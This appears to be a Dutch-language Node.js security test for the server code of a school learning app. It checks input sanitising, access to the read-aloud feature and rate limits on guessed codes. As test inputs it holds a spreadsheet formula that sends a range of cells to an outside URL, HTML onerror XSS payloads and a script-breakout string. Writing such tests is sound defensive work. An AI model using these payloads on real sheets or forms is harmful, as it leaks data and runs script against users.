// © 2026 Op Niveau. Beveiligingstest van server/Code.gs (zelfde bestand in Rekenen op Niveau en Taal op Niveau).
// Controleert: rem op raden van codes, schone invoer in de Sheet (geen formules, geen HTML), voorlezen alleen voor leerlingen,
// sterke willekeurige codes. Draai: node tools/beveiligingstest.js
const vm=require('vm');
const {maakServer}=require('./gs-mock.js');
const {ctx,bladen,props,cache,post}=maakServer();
let fouten=0; const ok=(v,t)=>{ if(!v){ fouten++; console.log('✗ '+t) } else console.log('✓ '+t) };
const leegRem=()=>{ for(const k in cache) if(k.startsWith('rem')) delete cache[k] };
const DOM=vm.runInContext('DOMEIN_IDS',ctx)[0];
props.DOCENT_CODE='juiste-docentcode'; props.INSCHRIJFCODE='WELKOM-2026';
ctx.setup();

// 1. naam: geen formule en geen HTML in de Sheet
const a=post({actie:'nieuw2',inschrijfcode:'WELKOM-2026',naam:'=IMPORTXML("https://x.nl?"&B2:B99;"//a")',klas:'klas 1 vwo'});
const rijA=bladen.Leerlingen.rijen.find(x=>x[0]===a.id);
ok(a.ok&&!/^[=+\-@]/.test(rijA[1])&&!/[<>"&]/.test(rijA[1]),'naam met formule wordt onschadelijk opgeslagen');
const b=post({actie:'nieuw2',inschrijfcode:'WELKOM-2026',naam:'<img src=x onerror=alert(1)> Bram',klas:'klas 1 vwo'});
ok(b.ok&&!/[<>]/.test(bladen.Leerlingen.rijen.find(x=>x[0]===b.id)[1]),'naam zonder HTML-tekens');
ok(/^\d{6}$/.test(a.code)&&/^VW1-[A-Z2-9]{4}$/.test(a.id),'herstelcode 6 cijfers, ID volgens patroon');

// 2. staat en events: geen script of formule in Leerlingen, Foutenlog en Sjablonen
const nu=Date.now(), X='<img src=x onerror=alert(1)>';
const st={ver:2,upd:nu,niv:X,max:X,tijd:X,aantal:X,dom:{},fb:{},toetsen:[],dag:{},week:{}};
let r=post({actie:'sync2',id:a.id,code:a.code,staat:st,events:[
  {t:'fout',eid:'e1',niveau:7,domein:'=HYPERLINK("https://x.nl")',leerdoel:'=1+1',opgave:'o1',type:'open',gegeven:'1',juist:'2'},
  {t:'item',eid:'i1',sj:"x');alert(1);//|open",ld:'x',vorm:'open',niv:7,goed:false,sec:20},
  {t:'item',eid:'i2',sj:'=1+1|open',ld:'x',vorm:'open',niv:7,goed:false,sec:20},
  {t:'item',eid:'i3',sj:DOM+'7.goed|open',ld:DOM+'7.goed',vorm:'open',niv:7,goed:true,sec:20}]});
ok(r.ok,'sync met rare staat lukt');
const rij=bladen.Leerlingen.rijen.find(x=>x[0]===a.id);
ok(typeof rij[6]==='number'&&typeof rij[7]==='number'&&typeof rij[10]==='number','niveau, hoogste niveau en aantal opgaven zijn getallen in Leerlingen');
const fl=bladen.Foutenlog.rijen.find(x=>x[0]==='e1');
ok(fl&&fl.every(c=>typeof c!=='string'||!/^[=+\-@]/.test(c)),'geen formule in Foutenlog (domein, leerdoel)');
r=post({actie:'itemanalyse',docentcode:'juiste-docentcode'});
ok(r.ok&&r.sjablonen.length===1&&r.sjablonen[0].Sjabloon===DOM+'7.goed|open','sjablonen met script- of formuletekens worden genegeerd');
ok(!post({actie:'sjabloonstatus',docentcode:'juiste-docentcode',sj:"a');alert(1)//",status:'geblokkeerd'}).ok,'beheerder kan geen sjabloon met scripttekens maken');

// 3. voorlezen alleen voor een echte leerling met de juiste code
props.ELEVENLABS_KEY='k'; props.ELEVENLABS_VOICE='v';
ctx.UrlFetchApp={ fetch:()=>{ throw new Error('mag niet naar ElevenLabs') } };
ok(post({actie:'tts',tekst:'Hallo'}).fout==='Stem niet beschikbaar','voorlezen zonder leerling geweigerd');
ok(post({actie:'tts',tekst:'Hallo',id:a.id,code:'000000'}).fout==='Stem niet beschikbaar','voorlezen met foute code geweigerd');

// 4. rem op raden van de docentcode (ook de master-code)
leegRem();
for(let i=0;i<30;i++) post({actie:'overzicht',docentcode:'gok'+i});
r=post({actie:'overzicht',docentcode:'juiste-docentcode'});
ok(!r.ok&&/Te veel foute pogingen/.test(r.fout),'na 30 foute docentcodes 10 minuten dicht');
leegRem(); ok(post({actie:'overzicht',docentcode:'juiste-docentcode'}).ok,'daarna werkt de juiste docentcode weer');
ok(!bladen.Logboek.rijen.some(x=>x[4]==='serverfout'),'foute codes komen niet als serverfout in het Logboek');

// 5. rem op raden van de inschrijfcode
leegRem();
for(let i=0;i<20;i++) post({actie:'nieuw2',inschrijfcode:'GOK-'+i+'-XYZ',naam:'Gok Test',klas:'klas 1 vwo'});
r=post({actie:'nieuw2',inschrijfcode:'WELKOM-2026',naam:'Echte Leerling',klas:'klas 1 vwo'});
ok(!r.ok&&/Te veel foute pogingen/.test(r.fout),'na 20 foute inschrijfcodes 10 minuten dicht');

// 6. rem op herstellen (ID's en codes raden)
leegRem();
for(let i=0;i<60;i++) post({actie:'herstel2',id:'VW1-'+String(1000+i),code:'123456'});
r=post({actie:'herstel2',id:a.id,code:a.code});
ok(!r.ok&&/Te veel foute pogingen/.test(r.fout),'na 60 foute herstelpogingen 10 minuten dicht');
leegRem(); ok(post({actie:'herstel2',id:a.id,code:a.code}).ok,'daarna werkt herstellen weer');

// 7. wachttijd bij een foute code valt buiten het slot
let inSlot=0, sliepInSlot=false;
ctx.LockService={ getScriptLock:()=>({tryLock:()=>{inSlot++;return true},releaseLock(){inSlot--}}), getDocumentLock:()=>({tryLock:()=>true,releaseLock(){}}) };
ctx.Utilities.sleep=()=>{ if(inSlot>0) sliepInSlot=true };
leegRem(); post({actie:'herstel2',id:a.id,code:'999999'}); post({actie:'nieuw2',inschrijfcode:'FOUT-CODE',naam:'Gok Test',klas:'klas 1 vwo'});
post({actie:'klasinstelling',docentcode:'fout',klas:'klas 1 vwo',toetsVrij:true});
ok(!sliepInSlot,'geen wachttijd binnen het slot (raders houden de klas niet op)');

console.log(fouten?`\n${fouten} beveiligingstest(s) mislukt`:'\nAlle beveiligingstests geslaagd'); process.exit(fouten?1:0);
